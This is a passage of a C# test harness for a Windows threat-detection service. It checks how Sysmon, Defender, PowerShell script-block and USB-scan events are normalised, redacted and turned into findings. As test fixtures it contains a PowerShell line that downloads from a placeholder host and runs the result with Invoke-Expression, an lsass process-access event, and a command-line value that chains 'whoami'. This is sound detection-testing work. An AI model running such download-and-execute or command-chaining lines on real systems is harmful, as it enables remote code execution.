using System.Security.Cryptography;
using System.Buffers.Binary;
using System.IO.Pipes;
using System.Runtime.Versioning;
using System.Text.Json;
using Microsoft.Data.Sqlite;
using SentinelCore.Demon2.Core;
using SentinelCore.Demon2.Service;

Console.OutputEncoding = new System.Text.UTF8Encoding(false);
return await Demon2Checks.RunAsync();

internal static class Demon2Checks
{
    private static int _passed;
    private static readonly DateTimeOffset Now = DateTimeOffset.Parse("2026-11-21T12:00:00Z");

    public static async Task<int> RunAsync()
    {
        try
        {
            await Check("Sysmon event normalization", NormalizeSysmonEvents);
            if (OperatingSystem.IsWindows())
                await Check("D2 desktop demo fixtures traverse detection and stay synthetic", ValidateD2DemoFixtures);
            await Check("Defender events normalize into privacy-minimized findings", NormalizeDefenderEvents);
            await Check("Removable-media scan events normalize into local audit records", NormalizeRemovableMediaEvents);
            await Check("Removable-media quarantine requires a successful correlated Defender action", AuditRemovableMediaQuarantines);
            await Check("PowerShell 4104 events produce category-only script findings", NormalizePowerShellEvents);
            if (OperatingSystem.IsWindows()) await Check("PowerShell policy limitation appears in sensor health", PowerShellConfigurationHealth);
            await Check("PowerShell 4104 policy status is explicit and read-only", PowerShellPolicyClassification);
            await Check("Security input and diagnostic logging boundaries", SecurityInputBoundaries);
            await Check("Common envelope validation and JSONL", ValidateAndPublishEnvelope);
            await Check("SESSION_CONTEXT_RESPONSE category validation", ValidateSessionContextResponse);
            if (OperatingSystem.IsWindows()) await Check("Persistent Named Pipe service session", PersistentNamedPipeSession);
            await Check("SQLite idempotence, cursor, and expiry", StoreAndExpiry);
            await Check("Native SQLite runtime version", VerifyNativeSqliteVersion);
            await Check("Versioned rule catalog", ValidateRuleCatalog);
            await Check("All 50 scenarios through Threat Monitor pipeline", ReplayScenariosThroughPipeline);
            await Check("Reference database integrity and replay", ReplayReferenceDatabase);
            await Check("Benign and suspicious chains", EvaluateRules);
            await Check("Telemetry gaps and bounded health", EvaluateTelemetryGaps);
            await Check("Pipeline resilience, malformed input, and recovery", PipelineResilience);
            await Check("Continuous pipeline stop and restart", ContinuousPipelineLifecycle);
            await Check("Background input closure keeps D2 running until STOP", BackgroundInputEofDoesNotStopMonitor);
            if (OperatingSystem.IsWindows()) await Check("Detached D2 process survives parent stdin closure", DetachedD2SurvivesParentInputClosure);
            await Check("Sustained-load performance measurement", SustainedLoadPerformance);
            Console.WriteLine($"Demon 2 checks passed: {_passed}.");
            return 0;
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine($"Demon 2 check failed: {ex}");
            return 1;
        }
    }

    private static async Task Check(string name, Func<Task> test)
    {
        await test();
        _passed++;
        Console.WriteLine($"PASS {name}");
    }

    private static Task NormalizeSysmonEvents()
    {
        var normalizer = new SysmonEventNormalizer();
        var validSha256 = new string('A', 64);
        var script = EventXml(1, 101, "Image", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            ("ProcessId", "0x1234"), ("ProcessGuid", "{p1}"), ("ParentProcessId", "0x0010"),
            ("ParentProcessGuid", "{p0}"), ("Signed", "false"), ("Hashes", "SHA256=" + validSha256));
        True(normalizer.TryNormalize(new(script, "bookmark-1"), out var normalized, out _), "Sysmon process event should normalize.");
        Equal(ThreatEventType.SCRIPT_ACTIVITY, normalized!.EventType, "Interpreter should map to script activity.");
        Equal(4660, normalized.ProcessId, "Hexadecimal process IDs should normalize.");
        Equal(validSha256, normalized.Sha256, "A correctly sized SHA256 should be extracted.");
        Equal("bookmark-1", normalized.SourceCursor, "Bookmark should be retained as the collector cursor.");
        Equal("{p0}", normalized.ParentProcessGuid, "Parent process GUID must remain available for chain reconstruction.");
        Equal(16, normalized.ParentProcessId, "Parent PID must normalize from hexadecimal.");

        var file = EventXml(11, 105, "TargetFilename", @"C:\Users\Public\created.bin", ("ProcessId", "41"), ("ProcessGuid", "{file-p}"));
        True(normalizer.TryNormalize(new(file, "bookmark-file"), out var fileEvent, out _), "Sysmon file create should normalize.");
        Equal(ThreatEventType.FILE_CREATED_OR_CHANGED, fileEvent!.EventType, "File create mapping.");
        Equal(@"C:\Users\Public\created.bin", fileEvent.TargetPath, "File target path must be preserved.");
        Equal("bookmark-file", fileEvent.SourceCursor, "File event must retain its source bookmark.");

        var connection = EventXml(3, 106, "DestinationHostname", "updates.example", ("ProcessId", "41"), ("DestinationPort", "443"));
        True(normalizer.TryNormalize(new(connection, null), out var network, out _), "Sysmon network connection should normalize.");
        Equal(ThreatEventType.NETWORK_CONNECTION, network!.EventType, "Sysmon event 3 is a network connection.");
        Equal("updates.example", network.RemoteHost, "Remote host should be retained.");
        var dns = EventXml(22, 107, "QueryName", "updates.example", ("ProcessId", "41"));
        True(normalizer.TryNormalize(new(dns, null), out var dnsEvent, out _), "Sysmon DNS query should normalize.");
        Equal(ThreatEventType.DOMAIN_QUERY, dnsEvent!.EventType, "DNS query must not be misrepresented as a connection or reputation verdict.");
        var loadedPath = @"C:\Users\Public\Temp\unsigned-module.dll";
        var imageLoad = EventXml(7, 115, "ImageLoaded", loadedPath, ("Image", @"C:\Program Files\Fixture\host.exe"),
            ("ProcessId", "41"), ("Signed", "false"));
        True(normalizer.TryNormalize(new(imageLoad, null), out var imageLoadEvent, out _), "Sysmon image-load event should normalize.");
        Equal(ThreatEventType.IMAGE_LOAD, imageLoadEvent!.EventType, "Sysmon event 7 should remain an image-load event.");
        Equal(loadedPath, imageLoadEvent.TargetPath, "The loaded module path must be mapped from ImageLoaded for rule evaluation.");
        var processAccess = EventXml(10, 117, "SourceImage", @"C:\Tools\observer.exe", ("SourceProcessId", "0x75"),
            ("TargetImage", @"C:\Windows\System32\lsass.exe"), ("GrantedAccess", "0x1010"));
        True(normalizer.TryNormalize(new(processAccess, null), out var processAccessEvent, out _), "Sysmon process-access event should normalize.");
        Equal(ThreatEventType.PROCESS_ACCESS, processAccessEvent!.EventType, "Sysmon event 10 should remain process-access evidence.");
        Equal(117, processAccessEvent.ProcessId, "Source process identity must be retained for access correlation.");
        Equal(@"C:\Windows\System32\lsass.exe", processAccessEvent.Fields?.GetValueOrDefault("targetImage"),
            "Target image must be retained for sensitive-process access rules.");
        Equal("0x1010", processAccessEvent.Fields?.GetValueOrDefault("grantedAccess"),
            "Granted access mask must be retained as rule evidence.");
        True(!normalizer.TryNormalize(new(EventXml(255, 108, "Image", "test.exe"), null), out _, out _),
            "Unsupported source events must not create normalized evidence.");
        var invalidHash = EventXml(1, 111, "Image", "app.exe", ("Hashes", "SHA256=ABC"));
        True(normalizer.TryNormalize(new(invalidHash, null), out var invalidHashEvent, out _),
            "A bad optional hash should not discard otherwise valid process telemetry.");
        True(invalidHashEvent!.Sha256 is null && invalidHashEvent.Fields?.GetValueOrDefault("invalidSha256") == "true",
            "An invalid optional hash must be marked unavailable rather than accepted as evidence.");
        True(new DetectionEngine().Evaluate(invalidHashEvent, [invalidHashEvent], Now).Gaps
            .Any(x => x.MissingFields.Contains("sha256")), "A malformed optional hash must remain visible as missing telemetry.");
        var invalidHost = EventXml(3, 113, "DestinationHostname", "not a valid host", ("ProcessId", "41"));
        True(normalizer.TryNormalize(new(invalidHost, null), out var invalidHostEvent, out _),
            "An invalid optional remote host should not discard otherwise valid network telemetry.");
        True(invalidHostEvent!.RemoteHost is null && invalidHostEvent.Fields?.GetValueOrDefault("invalidRemoteHost") == "true",
            "Invalid remote host text must not be exposed as a normalized destination.");
        True(new DetectionEngine().Evaluate(invalidHostEvent, [invalidHostEvent], Now).Gaps
            .Any(x => x.MissingFields.Contains("remoteHost")), "Invalid remote host data must remain visible as missing telemetry.");
        var commandLine = EventXml(1, 114, "Image", @"C:\Tools\odd & harmless.exe", ("CommandLine", "password=fixture-secret & whoami"),
            ("ProcessId", "40"));
        True(normalizer.TryNormalize(new(commandLine, null), out var opaquePathEvent, out _),
            "Untrusted process strings must be handled as telemetry, not commands.");
        Equal(@"C:\Tools\odd & harmless.exe", opaquePathEvent!.ImagePath, "Unusual image text remains opaque evidence.");
        True(opaquePathEvent.UserSid is null && opaquePathEvent.Fields?.ContainsKey("commandLine") != true,
            "User SID and command-line data must not be collected into canonical events.");
        True(!normalizer.TryNormalize(new(EventXml(3, 112, "DestinationIp", "192.0.2.1", ("DestinationPort", "70000")), null), out _, out _),
            "An out-of-range network port must be rejected as malformed telemetry.");
        True(!normalizer.TryNormalize(new(new string(' ', SysmonEventNormalizer.MaxSysmonXmlCharacters + 1), null), out _, out _),
            "Oversized provider XML must be rejected before parsing.");
        True(!normalizer.TryNormalize(new("<!DOCTYPE Event []><Event />", null), out _, out _),
            "DTD processing must be prohibited for provider XML.");

        var download = EventXml(15, 102, "TargetFilename", @"C:\Users\Public\demo.exe:Zone.Identifier", ("ProcessId", "0x200"));
        True(normalizer.TryNormalize(new(download, null), out var downloaded, out _), "Zone.Identifier should be observed as a download.");
        Equal(ThreatEventType.DOWNLOAD_OBSERVED, downloaded!.EventType, "Download stream mapping.");
        True(downloaded.TargetPath?.EndsWith("demo.exe", StringComparison.Ordinal) == true, "Zone stream suffix should be removed.");
        True(!normalizer.TryNormalize(new(EventXml(15, 109, "TargetFilename", @"C:\Users\Public\plain.exe"), null), out _, out _),
            "A generic file create must not be claimed as a download without Zone.Identifier evidence.");

        var persistence = EventXml(13, 103, "TargetObject", @"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Demo", ("ProcessId", "0x200"));
        True(normalizer.TryNormalize(new(persistence, null), out var changed, out _), "Run-key write should normalize.");
        Equal(ThreatEventType.PERSISTENCE_CHANGE, changed!.EventType, "Run-key event mapping.");
        True(!normalizer.TryNormalize(new(EventXml(13, 110, "TargetObject", @"\REGISTRY\MACHINE\SOFTWARE\Vendor\OrdinaryValue"), null), out _, out _),
            "An unrelated registry value must not be labeled persistence.");
        var configChange = EventXml(16, 104, "Configuration", "synthetic config change");
        True(normalizer.TryNormalize(new(configChange, null), out var configEvent, out _), "Sysmon configuration change should be observed.");
        var configResult = new DetectionEngine().Evaluate(configEvent!, [configEvent!], Now);
        True(configResult.Gaps.Count > 0 && configResult.Findings.Count == 0,
            "A source configuration change alone is telemetry health evidence, not a confirmed threat.");
        True(!normalizer.TryNormalize(new(EventXml(25, 104, "Image", "test.exe"), null), out _, out _), "Unmapped process-tampering event should be rejected visibly.");
        return Task.CompletedTask;
    }

    [SupportedOSPlatform("windows")]
    private static Task ValidateD2DemoFixtures()
    {
        var cases = new[]
        {
            (Id: D2SimulationPipe.DownloadScriptNetworkScenario, ExpectedRule: "download_chain"),
            (Id: D2SimulationPipe.RapidFileChangeBurstScenario, ExpectedRule: "file_burst")
        };
        foreach (var testCase in cases)
        {
            var raw = D2SimulationPipe.CreateFixture(Guid.NewGuid(), testCase.Id);
            True(raw.Count > 0, $"{testCase.Id} must generate events.");
            True(raw.All(record => record.SourceName == "Sysmon" && record.BookmarkXml is null),
                $"{testCase.Id} can inject generated cursor-free Sysmon records only.");

            var normalizer = new SysmonEventNormalizer();
            var events = new List<CanonicalEvent>();
            foreach (var record in raw)
            {
                True(normalizer.TryNormalize(record, out var item, out var error),
                    $"{testCase.Id} fixture should normalize: {error}");
                True(item!.Fields?.GetValueOrDefault("synthetic") == "true",
                    $"{testCase.Id} must stay marked synthetic after normalization.");
                events.Add(item);
            }

            var detector = new DetectionEngine();
            var findings = events.SelectMany(item => detector.Evaluate(item, events,
                item.TimestampUtc.AddSeconds(1)).Findings).ToArray();
            True(findings.Any(finding => finding.RuleId == testCase.ExpectedRule),
                $"{testCase.Id} should trigger the real {testCase.ExpectedRule} rule.");
        }

        True(D2SimulationPipe.CreateFixture(Guid.NewGuid(), D2SimulationPipe.RapidFileChangeBurstScenario)
            .Count == 30, "The rapid file-change demonstration injects telemetry only; it does not create files.");
        Throws<ArgumentOutOfRangeException>(() => D2SimulationPipe.CreateFixture(Guid.NewGuid(), "arbitrary-command"),
            "The simulator must reject arbitrary scenario names.");
        return Task.CompletedTask;
    }

    [SupportedOSPlatform("windows")]
    private static async Task PowerShellConfigurationHealth()
    {
        await using var source = new PowerShellScriptBlockEventSource();
        source.SetConfigurationStatus(PowerShellScriptBlockPolicy.Classify(null, null));
        var health = source.GetHealth();
        Equal(TelemetryState.Unavailable, health.State, "A watcher that has not started must be reported unavailable.");
        True(health.Error?.Contains("POWERSHELL_4104_UNCONFIGURED", StringComparison.Ordinal) == true,
            "The policy reason must remain visible in sensor health.");
    }

    private static Task PowerShellPolicyClassification()
    {
        True(PowerShellScriptBlockPolicy.Classify(true, false).StartsWith("POWERSHELL_4104_READY", StringComparison.Ordinal), "Machine policy enabled takes precedence.");
        True(PowerShellScriptBlockPolicy.Classify(false, true).StartsWith("POWERSHELL_4104_DISABLED", StringComparison.Ordinal), "Machine policy disabled takes precedence over user policy.");
        True(PowerShellScriptBlockPolicy.Classify(null, true).StartsWith("POWERSHELL_4104_READY", StringComparison.Ordinal), "Enabled user policy is reported ready.");
        True(PowerShellScriptBlockPolicy.Classify(null, false).StartsWith("POWERSHELL_4104_DISABLED", StringComparison.Ordinal), "Disabled user policy is reported accurately.");
        True(PowerShellScriptBlockPolicy.Classify(null, null).StartsWith("POWERSHELL_4104_UNCONFIGURED", StringComparison.Ordinal), "Missing policy is reported without writing it.");
        True(PowerShellScriptBlockPolicy.Classify(null, null, accessDenied: true).StartsWith("POWERSHELL_4104_ACCESS_DENIED", StringComparison.Ordinal), "Unreadable policy is distinguishable from missing policy.");
        return Task.CompletedTask;
    }

    private static Task NormalizeDefenderEvents()
    {
        var normalizer = new WindowsSecurityEventNormalizer();
        static string EventXmlForDefender(int eventId, int recordId, params (string Name, string Value)[] values)
        {
            var data = string.Join("", values.Select(value =>
                $"<Data Name=\"{System.Security.SecurityElement.Escape(value.Name)}\">{System.Security.SecurityElement.Escape(value.Value)}</Data>"));
            return $"<Event xmlns=\"http://schemas.microsoft.com/win/2004/08/events/event\"><System>"
                + "<Provider Name=\"Microsoft-Windows-Windows Defender\"/>"
                + $"<EventID>{eventId}</EventID><EventRecordID>{recordId}</EventRecordID>"
                + "<TimeCreated SystemTime=\"2026-11-21T12:00:00.000Z\"/></System>"
                + $"<EventData>{data}</EventData></Event>";
        }

        var privateThreatName = "fixture-threat-name-must-not-leave-D2";
        var privatePath = @"C:\Users\Fixture\Downloads\sample.bin";
        var alertXml = EventXmlForDefender(1116, 601, ("Severity Name", "Severe"), ("Threat Name", privateThreatName), ("Path", privatePath));
        True(normalizer.TryNormalize(new SysmonRecord(alertXml, "defender-cursor-601", SourceName: "WindowsDefender"),
            out var alert, out var alertError), "A Defender 1116 detection must normalize: " + alertError);
        Equal(ThreatEventType.DEFENDER_MALWARE_DETECTED, alert!.EventType, "Defender 1116 must remain a native malware detection.");
        Equal("WindowsDefender", alert.Source, "Defender evidence keeps its source identity.");
        Equal("defender-cursor-601", alert.SourceCursor, "Defender cursor is persisted with its own source key.");
        True(alert.Fields?.Values.Contains(privateThreatName, StringComparer.Ordinal) != true
            && alert.Fields?.Values.Contains(privatePath, StringComparer.Ordinal) != true,
            "Raw Defender threat names and paths must not be copied to the canonical event.");
        var finding = new DetectionEngine().Evaluate(alert, [alert], Now).Findings.Single();
        Equal("defender_malware_detection", finding.RuleId, "Defender detection must create a typed D2 finding.");
        Equal(ThreatSeverity.critical, finding.Severity, "A Defender severe classification maps to critical risk.");
        Equal(.99, finding.Confidence, "A native Defender detection uses the documented high-confidence rule.");
        Equal(1, finding.EvidenceRefs.Count, "The finding must resolve to its locally stored Defender event.");
        var futureAlert = alert with { EventId = "future-defender-alert", TimestampUtc = Now.AddDays(1) };
        var futureFinding = new DetectionEngine().Evaluate(futureAlert, [futureAlert], Now).Findings.Single();
        Equal("future-defender-alert", futureFinding.EvidenceRefs.Single(),
            "A direct Defender alert outside the correlation window must retain itself as evidence without crashing the monitor.");

        var protectionXml = EventXmlForDefender(5001, 602);
        True(normalizer.TryNormalize(new SysmonRecord(protectionXml, null, SourceName: "WindowsDefender"),
            out var protection, out _), "Defender 5001 must be recognized as protection telemetry.");
        var protectionFinding = new DetectionEngine().Evaluate(protection!, [protection!], Now).Findings.Single();
        Equal("defender_protection_disabled", protectionFinding.RuleId, "A disabled protection event must be visible to D3.");
        Equal("real_time_protection", protection!.Fields?.GetValueOrDefault("protectionFeature"),
            "The finding uses a feature category, not registry values or raw configuration.");

        var actionXml = EventXmlForDefender(1117, 603, ("Action Name", "Quarantine"));
        True(normalizer.TryNormalize(new SysmonRecord(actionXml, null, SourceName: "WindowsDefender"),
            out var action, out _), "Defender 1117 must be retained as action history.");
        Equal(0, new DetectionEngine().Evaluate(action!, [action!], Now).Findings.Count,
            "Defender's completed action is evidence history, not a duplicate new malware alert.");
        True(!normalizer.TryNormalize(new SysmonRecord(EventXmlForDefender(1000, 604), null, SourceName: "WindowsDefender"),
            out _, out _), "Events outside the source allowlist must not be normalized.");
        True(!normalizer.TryNormalize(new SysmonRecord("<!DOCTYPE Event []><Event />", null, SourceName: "WindowsDefender"),
            out _, out _), "Defender XML must prohibit DTD processing.");
        return Task.CompletedTask;
    }

    private static Task NormalizePowerShellEvents()
    {
        static string EventXmlForPowerShell(int eventId, int recordId, string scriptText, string path = "")
        {
            var escapedScript = System.Security.SecurityElement.Escape(scriptText);
            var escapedPath = System.Security.SecurityElement.Escape(path);
            return $"<Event xmlns=\"http://schemas.microsoft.com/win/2004/08/events/event\"><System>"
                + "<Provider Name=\"Microsoft-Windows-PowerShell\"/>"
                + $"<EventID>{eventId}</EventID><EventRecordID>{recordId}</EventRecordID>"
                + "<TimeCreated SystemTime=\"2026-11-21T12:00:00.000Z\"/><Execution ProcessID=\"3552\"/>"
                + "</System><EventData>"
                + $"<Data Name=\"MessageNumber\">1</Data><Data Name=\"MessageTotal\">1</Data><Data Name=\"ScriptBlockText\">{escapedScript}</Data>"
                + $"<Data Name=\"ScriptBlockId\">fixture-script-block</Data><Data Name=\"Path\">{escapedPath}</Data>"
                + "</EventData></Event>";
        }

        var normalizer = new WindowsSecurityEventNormalizer();
        const string rawScriptMarker = "FixtureSecretDoNotPersist";
        const string rawPath = @"C:\Users\Fixture\AppData\Local\Temp\private-script.ps1";
        var riskyScript = "$client = New-Object Net.WebClient; $code = $client.DownloadString('https://example.invalid/payload'); Invoke-Expression $code; # " + rawScriptMarker;
        var xml = EventXmlForPowerShell(4104, 701, riskyScript, rawPath);
        True(normalizer.TryNormalize(new SysmonRecord(xml, "powershell-cursor-701", SourceName: "PowerShell"),
            out var scriptEvent, out var error), "PowerShell 4104 event should normalize: " + error);
        Equal(ThreatEventType.SCRIPT_ACTIVITY, scriptEvent!.EventType, "PowerShell 4104 remains script activity evidence.");
        Equal("PowerShell", scriptEvent.Source, "PowerShell evidence keeps its source identity.");
        Equal(3552, scriptEvent.ProcessId, "PowerShell host PID is retained for process correlation.");
        Equal("powershell-cursor-701", scriptEvent.SourceCursor, "PowerShell bookmark is kept as the source cursor.");
        Equal("REMOTE_CONTENT_EXECUTION", scriptEvent.Fields?.GetValueOrDefault("scriptIndicators"),
            "Remote download plus dynamic execution maps to a fixed indicator category.");
        Equal("false", scriptEvent.Fields?.GetValueOrDefault("scriptTextStored"), "The canonical record explicitly marks raw script text as unstored.");
        True(scriptEvent.TargetPath is null && scriptEvent.Fields?.Values.Contains(rawPath, StringComparer.Ordinal) != true,
            "The original script path is not copied to SentinelCore telemetry.");
        var serialized = JsonSerializer.Serialize(scriptEvent);
        True(!serialized.Contains(rawScriptMarker, StringComparison.Ordinal) && !serialized.Contains("DownloadString", StringComparison.Ordinal)
            && !serialized.Contains("Invoke-Expression", StringComparison.Ordinal) && !serialized.Contains(rawPath, StringComparison.Ordinal),
            "Raw script source, sensitive marker and path must not enter the stored canonical event.");

        var finding = new DetectionEngine().Evaluate(scriptEvent, [scriptEvent], Now).Findings.Single();
        Equal("powershell_script_indicators", finding.RuleId, "Sensitive script indicator combinations produce a typed finding.");
        Equal(ThreatSeverity.medium, finding.Severity, "The script-block indicator rule asks for review; it does not claim confirmed execution.");
        True(finding.Summary.Contains("ne prouve pas", StringComparison.OrdinalIgnoreCase),
            "The finding explains that a script-block event does not prove execution or success.");

        const string benignScript = "Get-Date; Write-Output 'fixture benign script'";
        True(normalizer.TryNormalize(new SysmonRecord(EventXmlForPowerShell(4104, 702, benignScript), null, SourceName: "PowerShell"),
            out var benign, out _), "Benign script-block event should normalize.");
        Equal("none", benign!.Fields?.GetValueOrDefault("scriptIndicators"), "Benign scripts have no high-signal indicator category.");
        Equal(0, new DetectionEngine().Evaluate(benign, [benign], Now).Findings.Count,
            "An ordinary script block alone should not create a threat finding.");
        True(!normalizer.TryNormalize(new SysmonRecord(EventXmlForPowerShell(4103, 703, riskyScript), null, SourceName: "PowerShell"), out _, out _),
            "Only allowlisted PowerShell event 4104 is parsed as script-block telemetry.");
        True(!normalizer.TryNormalize(new SysmonRecord("<!DOCTYPE Event []><Event />", null, SourceName: "PowerShell"), out _, out _),
            "PowerShell event XML prohibits DTD processing.");
        return Task.CompletedTask;
    }

    private static Task NormalizeRemovableMediaEvents()
    {
        var scanId = Guid.NewGuid().ToString("D");
        var xml = EventXml(3, 801, "ScanId", scanId,
            ("DriveRoot", @"E:\"), ("Status", "COMPLETED_NO_DETECTION_RECORDED"),
            ("Scanner", "Microsoft Defender Antivirus"), ("ExitCode", "0"),
            ("MatchingDetectionEvents", "0"),
            ("MatchingQuarantineActions", "0"),
            ("Summary", "Aucune détection correspondant à ce lecteur n’a été enregistrée pendant cette période."));
        True(RemovableMediaEventNormalizer.TryNormalize(new SysmonRecord(xml, null, SourceName: "RemovableMedia"),
            out var item, out var reason), "A bounded USB scan event should normalize: " + reason);
        Equal(ThreatEventType.REMOVABLE_MEDIA_SCAN_COMPLETED, item!.EventType,
            "A completed Defender scan is an audit event, not an independent threat verdict.");
        Equal(@"E:\", item.TargetPath, "The scan report identifies only the selected drive root.");
        Equal(scanId.Replace("-", "", StringComparison.Ordinal), item.Fields?.GetValueOrDefault("correlationId"),
            "The insertion and scan lifecycle use one correlation ID.");
        Equal("0", item.Fields?.GetValueOrDefault("matchingQuarantineActions"),
            "An observed zero stays distinct from an unavailable quarantine count.");
        Equal(0, new DetectionEngine().Evaluate(item, [item], Now).Findings.Count,
            "A scan with no matching detection does not create a threat finding.");

        var invalid = EventXml(3, 802, "ScanId", scanId, ("DriveRoot", @"E:\private\"),
            ("Status", "COMPLETED"), ("Scanner", "Microsoft Defender Antivirus"),
            ("Summary", "bounded summary"));
        True(!RemovableMediaEventNormalizer.TryNormalize(new SysmonRecord(invalid, null, SourceName: "RemovableMedia"),
            out _, out _), "A report cannot select an arbitrary path below a drive root.");
        var unapproved = EventXml(3, 803, "ScanId", scanId, ("DriveRoot", @"E:\"),
            ("RawThreatName", "must-not-be-stored"));
        True(!RemovableMediaEventNormalizer.TryNormalize(new SysmonRecord(unapproved, null, SourceName: "RemovableMedia"),
            out _, out _), "The report parser rejects fields outside its small allowlist.");
        return Task.CompletedTask;
    }

    private static Task AuditRemovableMediaQuarantines()
    {
        const string detectionId = "{1E7007D8-B3BD-4EE2-973D-2F9141F1F1C0}";
        const string anotherDetectionId = "{1E7007D8-B3BD-4EE2-973D-2F9141F1F1C1}";
        const string usbResource = @"file:_E:\validation\test.txt";
        var audit = new RemovableMediaDefenderAudit(@"E:\");
        var detection = EventXml(1116, 901, "Detection ID", detectionId, ("Path", usbResource), ("Severity Name", "Grave"));
        audit.Record(1116, detection);
        audit.Record(1116, detection);
        audit.Record(1116, EventXml(1116, 902, "Detection ID", anotherDetectionId, ("Path", @"file:_C:\validation_SE:\test.txt")));
        Equal(2, audit.DetectionCount, "Only events on the scanned drive contribute to the existing 1116 event count.");
        Equal(2, audit.Severities.GetValueOrDefault("critique"), "Localized severity remains available.");
        Equal(0, audit.QuarantineCount, "Event 1116 alone confirms a detection.");

        audit.Record(1117, EventXml(1117, 903, "Detection ID", detectionId, ("Path", usbResource),
            ("Action ID", "3"), ("Error Code", "0x00000000")));
        audit.Record(1117, EventXml(1117, 904, "Detection ID", detectionId, ("Path", usbResource),
            ("Action ID", "2"), ("Error Code", "0x80004005")));
        audit.Record(1117, EventXml(1117, 905, "Detection ID", anotherDetectionId, ("Path", usbResource),
            ("Action ID", "2"), ("Error Code", "0x00000000")));
        Equal(0, audit.QuarantineCount, "Removal, errors and unrelated actions cannot confirm a quarantine.");

        var action = EventXml(1117, 906, "Detection ID", detectionId, ("Path", usbResource),
            ("Action ID", "2"), ("Error Code", "0x00000000"));
        audit.Record(1117, action);
        audit.Record(1117, action);
        Equal(1, audit.QuarantineCount, "A later successful action on the same Defender detection is counted once.");
        True(!audit.HasUnconfirmedDetection, "Duplicate 1116 events share one Defender remediation outcome.");

        var legacy = JsonSerializer.Deserialize<RemovableMediaScanReport>("""
            {"status":"COMPLETED_WITH_DETECTIONS","matchingDetectionEvents":1,"severityCounts":{}}
            """, new JsonSerializerOptions(JsonSerializerDefaults.Web))!;
        Equal<int?>(null, legacy.MatchingQuarantineActions, "Older reports leave quarantine unrecorded.");
        return Task.CompletedTask;
    }

    private static async Task SecurityInputBoundaries()
    {
        var directory = Path.Combine(Path.GetTempPath(), "sentinelcore-d2-log-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(directory);
        try
        {
            var console = new StringWriter();
            using (var writer = new ServiceErrorLogWriter(directory, console))
            {
                writer.WriteLine("token=fixture-secret password='private phrase' authorization:BearerValue");
                writer.Write("secret=inline-secret");
                writer.Flush();
            }
            var logPath = Directory.GetFiles(directory, "*.log").Single();
            var contents = File.ReadAllText(logPath);
            True(contents.Contains("[REDACTED]", StringComparison.Ordinal), "Diagnostic logs should redact secret-like fields.");
            True(!contents.Contains("fixture-secret", StringComparison.Ordinal) && !contents.Contains("private phrase", StringComparison.Ordinal)
                && !contents.Contains("BearerValue", StringComparison.Ordinal) && !contents.Contains("inline-secret", StringComparison.Ordinal),
                "Secret values must not be persisted in service logs.");
            True(contents.StartsWith(DateTime.UtcNow.ToString("yyyy-MM-dd", System.Globalization.CultureInfo.InvariantCulture), StringComparison.Ordinal),
                "Persisted logs must be timestamped in UTC.");
            using (var detachedWriter = new ServiceErrorLogWriter(directory, new DisconnectedTextWriter()))
                detachedWriter.WriteLine("background diagnostic remains persisted");
            contents = File.ReadAllText(logPath);
            True(contents.Contains("background diagnostic remains persisted", StringComparison.Ordinal),
                "A detached D2 console pipe must not prevent persistent diagnostics after the Centre closes.");
        }
        finally { if (Directory.Exists(directory)) Directory.Delete(directory, recursive: true); }
        var databasePath = Path.Combine(Path.GetTempPath(), "sentinelcore-d2-store-blocked-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(databasePath);
        try
        {
            await using var store = new SqliteEventStore(databasePath);
            await ThrowsAsync<SqliteException>(() => store.InitializeAsync(),
                "An unavailable SQLite target must fail explicitly instead of silently losing telemetry.");
        }
        finally { if (Directory.Exists(databasePath)) Directory.Delete(databasePath, recursive: true); }

        if (OperatingSystem.IsWindows())
        {
            var identity = System.Security.Principal.WindowsIdentity.GetCurrent();
            var principal = new System.Security.Principal.WindowsPrincipal(identity);
            Console.WriteLine($"SECURITY|testProcessElevated={principal.IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator)}");
        }
    }

    private static async Task ValidateAndPublishEnvelope()
    {
        var testNow = DateTimeOffset.UtcNow;
        var finding = MakeFinding("rule", ["e1"]) with { FirstSeenUtc = testNow, LastSeenUtc = testNow, ExpiresAtUtc = testNow.AddMinutes(1) };
        var envelope = InterDaemonEnvelopeFactory.ForFinding(finding, testNow);
        True(InterDaemonEnvelopeValidator.TryValidate(envelope, testNow, out _), "Valid v1 finding envelope should pass.");
        True(envelope.Payload.TryGetProperty("synthetic", out var ordinarySynthetic) && ordinarySynthetic.ValueKind == JsonValueKind.False,
            "Production findings must explicitly retain a non-synthetic provenance marker.");
        var fixtureEnvelope = InterDaemonEnvelopeFactory.ForFinding(finding, testNow, synthetic: true);
        True(fixtureEnvelope.Payload.TryGetProperty("synthetic", out var fixtureSynthetic) && fixtureSynthetic.ValueKind == JsonValueKind.True,
            "Synthetic D2 findings must carry their provenance marker across the inter-daemon contract.");
        var expired = envelope with { ExpiresAtUtc = testNow.AddSeconds(-1) };
        True(!InterDaemonEnvelopeValidator.TryValidate(expired, testNow, out _), "Expired messages must be rejected.");
        var action = envelope with { MessageType = "ACTION_REQUEST" };
        True(!InterDaemonEnvelopeValidator.TryValidate(action, testNow, out _), "D2 must reject action messages.");
        True(!InterDaemonEnvelopeValidator.TryValidate(envelope with { TimestampUtc = testNow.ToOffset(TimeSpan.FromHours(1)) }, testNow, out _), "Envelope timestamps with a non-UTC offset must be rejected.");
        True(!InterDaemonEnvelopeValidator.TryValidate(envelope with { MessageId = Guid.Empty }, testNow, out _), "Empty message ids must be rejected.");
        var badConfidence = envelope with { Payload = JsonSerializer.SerializeToElement(new { findingId = "f", ruleId = "r", ruleVersion = 1, severity = "high", confidence = 2, firstSeenUtc = Now, lastSeenUtc = Now, summary = "s", facts = Array.Empty<object>(), evidenceRefs = new[] { "e1" }, missingTelemetry = Array.Empty<string>() }, new JsonSerializerOptions(JsonSerializerDefaults.Web)) };
        True(!InterDaemonEnvelopeValidator.TryValidate(badConfidence, testNow, out _), "Finding payload confidence outside 0..1 must be rejected.");
        var badRefs = envelope with { Payload = JsonSerializer.SerializeToElement(new { findingId = "f", ruleId = "r", ruleVersion = 1, severity = "high", confidence = .5, firstSeenUtc = Now, lastSeenUtc = Now, summary = "s", facts = Array.Empty<object>(), evidenceRefs = Array.Empty<string>(), missingTelemetry = Array.Empty<string>() }, new JsonSerializerOptions(JsonSerializerDefaults.Web)) };
        True(!InterDaemonEnvelopeValidator.TryValidate(badRefs, testNow, out _), "Finding with no evidence references must be rejected.");
